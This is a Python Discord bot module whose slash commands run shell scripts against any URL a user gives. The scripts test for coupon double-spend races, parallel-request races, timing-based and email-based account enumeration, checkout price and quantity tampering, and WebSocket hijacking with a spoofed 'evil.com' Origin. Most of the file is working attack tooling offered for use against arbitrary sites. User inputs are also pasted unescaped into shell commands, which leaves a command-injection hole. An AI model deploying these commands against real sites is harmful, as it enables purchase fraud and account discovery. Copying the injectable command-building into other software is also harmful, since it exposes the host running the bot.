import discord
from discord import app_commands
from discord.ext import commands


class RaceLogic(commands.Cog):
    def __init__(self, bot):
        self.bot = bot

    # ── Race Condition: Coupon/Promo ───────────────────────────────
    @app_commands.command(name="race_coupon", description="Send parallel requests to test coupon/promo endpoint for double-spend")
    @app_commands.describe(url="The coupon redemption URL", data="POST data (e.g., code=PROMO50)", threads="Parallel requests (default 20)")
    async def race_coupon(self, interaction: discord.Interaction, url: str, data: str = "code=PROMO50", threads: int = 20):
        utils = self.bot.get_cog('Utils')
        if not utils:
            await interaction.response.send_message("Error: Utils cog not found.")
            return

        threads = min(max(threads, 1), 200)
        cmd = (
            f"echo '⏱️ Race Condition Test: Coupon Double-Spend' && "
            f"echo '--- [Sending {threads} parallel requests] ---' && "
            f"for i in $(seq 1 {threads}); do "
            f"  (curl -s -X POST \"{url}\" -d \"{data}\" -o /dev/null -w \"Request $i: HTTP %{{http_code}} | Size: %{{size_download}}\\n\" 2>&1) & "
            f"done | sort && wait && "
            f"echo '--- [Analysis] ---' && "
            f"echo '[!] Check above: if multiple requests returned success (HTTP 200 with similar size), the coupon was redeemed multiple times.' && "
            f"echo '[+] Race condition test complete'"
        )
        await utils.run_smart_command(interaction, f"⏱️ Race Coupon: {url}", cmd)

    # ── Race Condition: Generic Endpoint ───────────────────────────
    @app_commands.command(name="race_test", description="Generic race condition tester — fire N parallel requests at any endpoint")
    @app_commands.describe(url="The target endpoint URL", method="HTTP method (GET/POST)", data="POST body data (optional)", threads="Parallel requests (default 30)")
    async def race_test(self, interaction: discord.Interaction, url: str, method: str = "POST", data: str = "", threads: int = 30):
        utils = self.bot.get_cog('Utils')
        if not utils:
            await interaction.response.send_message("Error: Utils cog not found.")
            return

        threads = min(max(threads, 1), 200)
        data_flag = f"-d \"{data}\"" if data else ""
        cmd = (
            f"echo '⏱️ Race Condition: {threads}x parallel {method}' && "
            f"echo '--- [Firing] ---' && "
            f"results=$(mktemp) && "
            f"for i in $(seq 1 {threads}); do "
            f"  (curl -s -X {method} \"{url}\" {data_flag} -w \"$i|%{{http_code}}|%{{size_download}}\\n\" -o /dev/null 2>&1 >> \"$results\") & "
            f"done && wait && "
            f"echo '--- [Results] ---' && "
            f"echo 'Req|Status|Size' && "
            f"sort -t'|' -k1 -n \"$results\" && "
            f"echo '--- [Summary] ---' && "
            f"success=$(grep -c '|200|\\||201|\\||302|' \"$results\" 2>/dev/null || echo 0) && "
            f"echo \"[!] Successful responses: $success / {threads}\" && "
            f"sizes=$(awk -F'|' '{{print $3}}' \"$results\" | sort -u | wc -l) && "
            f"echo \"[!] Unique response sizes: $sizes\" && "
            f"[ \"$success\" -gt 1 ] && echo '[+] Success: Multiple successful responses — potential race condition' || echo '[-] Single or no successful response' && "
            f"rm -f \"$results\""
        )
        await utils.run_smart_command(interaction, f"⏱️ Race Test: {url}", cmd)

    # ── Timing-based User Enumeration ─────────────────────────────
    @app_commands.command(name="timing_enum", description="Detect valid usernames via login response time differences")
    @app_commands.describe(url="The login endpoint URL", user_field="Username parameter name", pass_field="Password parameter name", users="Comma-separated usernames to test")
    async def timing_enum(self, interaction: discord.Interaction, url: str, user_field: str = "username", pass_field: str = "password", users: str = "admin,root,test,user,guest,info,support,contact,administrator"):
        utils = self.bot.get_cog('Utils')
        if not utils:
            await interaction.response.send_message("Error: Utils cog not found.")
            return

        cmd = (
            f"echo '⏱️ Timing-based User Enumeration: {url}' && "
            f"echo '--- [Baseline: random user] ---' && "
            f"base_time=$(curl -s -X POST \"{url}\" -d \"{user_field}=xyznonexistent99&{pass_field}=wrongpass\" "
            f"  -o /dev/null -w '%{{time_total}}' 2>/dev/null) && "
            f"echo \"[~] Baseline (nonexistent user): ${{base_time}}s\" && "
            f"echo '--- [Testing users] ---' && "
            f"IFS=',' read -ra user_list <<< \"{users}\" && "
            f"for u in \"${{user_list[@]}}\"; do "
            f"  t=$(curl -s -X POST \"{url}\" -d \"{user_field}=$u&{pass_field}=wrongpass\" "
            f"    -o /dev/null -w '%{{time_total}}' 2>/dev/null); "
            f"  diff=$(python3 -c \"print(abs($t - $base_time))\" 2>/dev/null); "
            f"  echo \"[~] $u: ${{t}}s (delta: ${{diff}}s)\"; "
            f"  if python3 -c \"exit(0 if abs($t - $base_time) > 0.3 else 1)\" 2>/dev/null; then "
            f"    echo \"[!] ANOMALY: $u has significant timing difference!\"; "
            f"    echo \"[+] Success: $u may be a valid username\"; "
            f"  fi; "
            f"done && "
            f"echo '[*] Timing enumeration complete'"
        )
        await utils.run_smart_command(interaction, f"⏱️ Timing Enum: {url}", cmd)

    # ── Price/Quantity Tamper ──────────────────────────────────────
    @app_commands.command(name="price_tamper", description="Test checkout/cart for price, quantity, and discount manipulation")
    @app_commands.describe(url="The checkout/cart API endpoint", data="Original POST body (e.g., product_id=1&price=99.99&qty=1)")
    async def price_tamper(self, interaction: discord.Interaction, url: str, data: str = "product_id=1&price=99.99&qty=1"):
        utils = self.bot.get_cog('Utils')
        if not utils:
            await interaction.response.send_message("Error: Utils cog not found.")
            return

        cmd = (
            f"echo '💰 Price/Quantity Tampering: {url}' && "
            f"echo '--- [Original Request] ---' && "
            f"orig=$(curl -s -X POST \"{url}\" -d \"{data}\") && "
            f"orig_len=${{#orig}} && "
            f"echo \"[~] Original response length: $orig_len\" && "
            f"echo '--- [Price = 0] ---' && "
            f"tampered=$(echo \"{data}\" | sed 's/price=[0-9.]*/price=0/') && "
            f"r=$(curl -s -X POST \"{url}\" -d \"$tampered\") && "
            f"echo \"[~] price=0 -> Length: ${{#r}}\" && "
            f"[ \"${{#r}}\" != \"$orig_len\" ] && echo '[!] Different response with price=0!' && "
            f"echo '--- [Price = -1] ---' && "
            f"tampered=$(echo \"{data}\" | sed 's/price=[0-9.]*/price=-1/') && "
            f"r=$(curl -s -X POST \"{url}\" -d \"$tampered\") && "
            f"echo \"[~] price=-1 -> Length: ${{#r}}\" && "
            f"echo '--- [Quantity = 0] ---' && "
            f"tampered=$(echo \"{data}\" | sed 's/qty=[0-9]*/qty=0/') && "
            f"r=$(curl -s -X POST \"{url}\" -d \"$tampered\") && "
            f"echo \"[~] qty=0 -> Length: ${{#r}}\" && "
            f"echo '--- [Quantity = -1] ---' && "
            f"tampered=$(echo \"{data}\" | sed 's/qty=[0-9]*/qty=-1/') && "
            f"r=$(curl -s -X POST \"{url}\" -d \"$tampered\") && "
            f"echo \"[~] qty=-1 -> Length: ${{#r}}\" && "
            f"echo '--- [Quantity = 999999] ---' && "
            f"tampered=$(echo \"{data}\" | sed 's/qty=[0-9]*/qty=999999/') && "
            f"r=$(curl -s -X POST \"{url}\" -d \"$tampered\") && "
            f"echo \"[~] qty=999999 -> Length: ${{#r}}\" && "
            f"echo '--- [Price = 0.01] ---' && "
            f"tampered=$(echo \"{data}\" | sed 's/price=[0-9.]*/price=0.01/') && "
            f"r=$(curl -s -X POST \"{url}\" -d \"$tampered\") && "
            f"echo \"[~] price=0.01 -> Length: ${{#r}}\" && "
            f"echo '[+] Tamper test complete — compare response sizes for anomalies'"
        )
        await utils.run_smart_command(interaction, f"💰 Price Tamper: {url}", cmd)

    # ── Response Diff ─────────────────────────────────────────────
    @app_commands.command(name="diff_response", description="Compare two HTTP responses side-by-side (auth vs unauth, user A vs B)")
    @app_commands.describe(url1="First URL", url2="Second URL", header1="Optional header for URL1 (e.g., Cookie: session=abc)", header2="Optional header for URL2")
    async def diff_response(self, interaction: discord.Interaction, url1: str, url2: str, header1: str = "", header2: str = ""):
        utils = self.bot.get_cog('Utils')
        if not utils:
            await interaction.response.send_message("Error: Utils cog not found.")
            return

        h1_flag = f"-H \"{header1}\"" if header1 else ""
        h2_flag = f"-H \"{header2}\"" if header2 else ""
        cmd = (
            f"echo '📊 Response Diff Analysis' && "
            f"echo '--- [Fetching Response 1] ---' && "
            f"curl -s {h1_flag} \"{url1}\" > /tmp/resp1.txt 2>/dev/null && "
            f"echo \"[!] URL1 size: $(wc -c < /tmp/resp1.txt) bytes\" && "
            f"echo '--- [Fetching Response 2] ---' && "
            f"curl -s {h2_flag} \"{url2}\" > /tmp/resp2.txt 2>/dev/null && "
            f"echo \"[!] URL2 size: $(wc -c < /tmp/resp2.txt) bytes\" && "
            f"echo '--- [Diff] ---' && "
            f"diff_out=$(diff /tmp/resp1.txt /tmp/resp2.txt) && "
            f"if [ -z \"$diff_out\" ]; then "
            f"  echo '[-] Responses are IDENTICAL'; "
            f"else "
            f"  echo \"$diff_out\" | head -50; "
            f"  echo '[+] Success: Responses differ'; "
            f"fi && "
            f"rm -f /tmp/resp1.txt /tmp/resp2.txt"
        )
        await utils.run_smart_command(interaction, "📊 Response Diff", cmd)

    # ── WebSocket Auth Bypass ─────────────────────────────────────
    @app_commands.command(name="ws_test", description="Test WebSocket endpoint for auth bypass and CSWSH (Cross-Site WebSocket Hijacking)")
    @app_commands.describe(url="The WebSocket URL (ws:// or wss://)", message="Message to send after connecting")
    async def ws_test(self, interaction: discord.Interaction, url: str, message: str = "{\"type\":\"ping\"}"):
        utils = self.bot.get_cog('Utils')
        if not utils:
            await interaction.response.send_message("Error: Utils cog not found.")
            return

        cmd = (
            f"echo '🔌 WebSocket Test: {url}' && "
            f"echo '--- [No-Auth Connection] ---' && "
            f"python3 -c \"\n"
            f"import asyncio, sys\n"
            f"try:\n"
            f"    import websockets\n"
            f"except ImportError:\n"
            f"    print('[-] websockets not installed, using curl fallback')\n"
            f"    sys.exit(1)\n"
            f"async def test():\n"
            f"    try:\n"
            f"        async with websockets.connect('{url}', extra_headers={{'Origin': 'https://evil.com'}}) as ws:\n"
            f"            print('[!] Connected without auth!')\n"
            f"            print('[!] Origin: evil.com accepted (CSWSH possible)')\n"
            f"            await ws.send('{message}')\n"
            f"            resp = await asyncio.wait_for(ws.recv(), timeout=5)\n"
            f"            print(f'[!] Response: {{resp[:200]}}')\n"
            f"            print('[+] Success: WebSocket accessible without auth')\n"
            f"    except Exception as e:\n"
            f"        print(f'[-] Connection failed: {{e}}')\n"
            f"asyncio.run(test())\n"
            f"\" 2>&1 || "
            f"echo '[-] WebSocket test requires websockets library (pip install websockets)'"
        )
        await utils.run_smart_command(interaction, f"🔌 WS Test: {url}", cmd)

    # ── Email Enumeration ─────────────────────────────────────────
    @app_commands.command(name="email_enum", description="Detect email enumeration via response differences on registration/forgot-password")
    @app_commands.describe(url="The endpoint URL (registration or forgot-password)", param="Email parameter name", emails="Comma-separated emails to test")
    async def email_enum(self, interaction: discord.Interaction, url: str, param: str = "email",
                         emails: str = "admin@test.com,nonexistent12345@test.com,info@test.com,support@test.com"):
        utils = self.bot.get_cog('Utils')
        if not utils:
            await interaction.response.send_message("Error: Utils cog not found.")
            return

        cmd = (
            f"echo '📧 Email Enumeration: {url}' && "
            f"echo '--- [Baseline: definitely-fake email] ---' && "
            f"base=$(curl -s -X POST \"{url}\" -d \"{param}=xyzfake9999@nonexistent.invalid\" 2>/dev/null) && "
            f"base_len=${{#base}} && "
            f"base_code=$(curl -s -o /dev/null -w '%{{http_code}}' -X POST \"{url}\" -d \"{param}=xyzfake9999@nonexistent.invalid\" 2>/dev/null) && "
            f"echo \"[~] Baseline: HTTP $base_code | Length: $base_len\" && "
            f"echo '--- [Testing emails] ---' && "
            f"IFS=',' read -ra email_list <<< \"{emails}\" && "
            f"for e in \"${{email_list[@]}}\"; do "
            f"  r=$(curl -s -X POST \"{url}\" -d \"{param}=$e\" 2>/dev/null); "
            f"  r_len=${{#r}}; "
            f"  r_code=$(curl -s -o /dev/null -w '%{{http_code}}' -X POST \"{url}\" -d \"{param}=$e\" 2>/dev/null); "
            f"  echo \"[~] $e: HTTP $r_code | Length: $r_len\"; "
            f"  if [ \"$r_len\" != \"$base_len\" ] || [ \"$r_code\" != \"$base_code\" ]; then "
            f"    echo \"[!] ANOMALY: $e has different response (HTTP $r_code vs $base_code, len $r_len vs $base_len)\"; "
            f"    echo \"[+] Success: $e may exist (enumeration possible)\"; "
            f"  fi; "
            f"done && "
            f"echo '[*] Email enumeration complete'"
        )
        await utils.run_smart_command(interaction, f"📧 Email Enum: {url}", cmd)


async def setup(bot):
    await bot.add_cog(RaceLogic(bot))
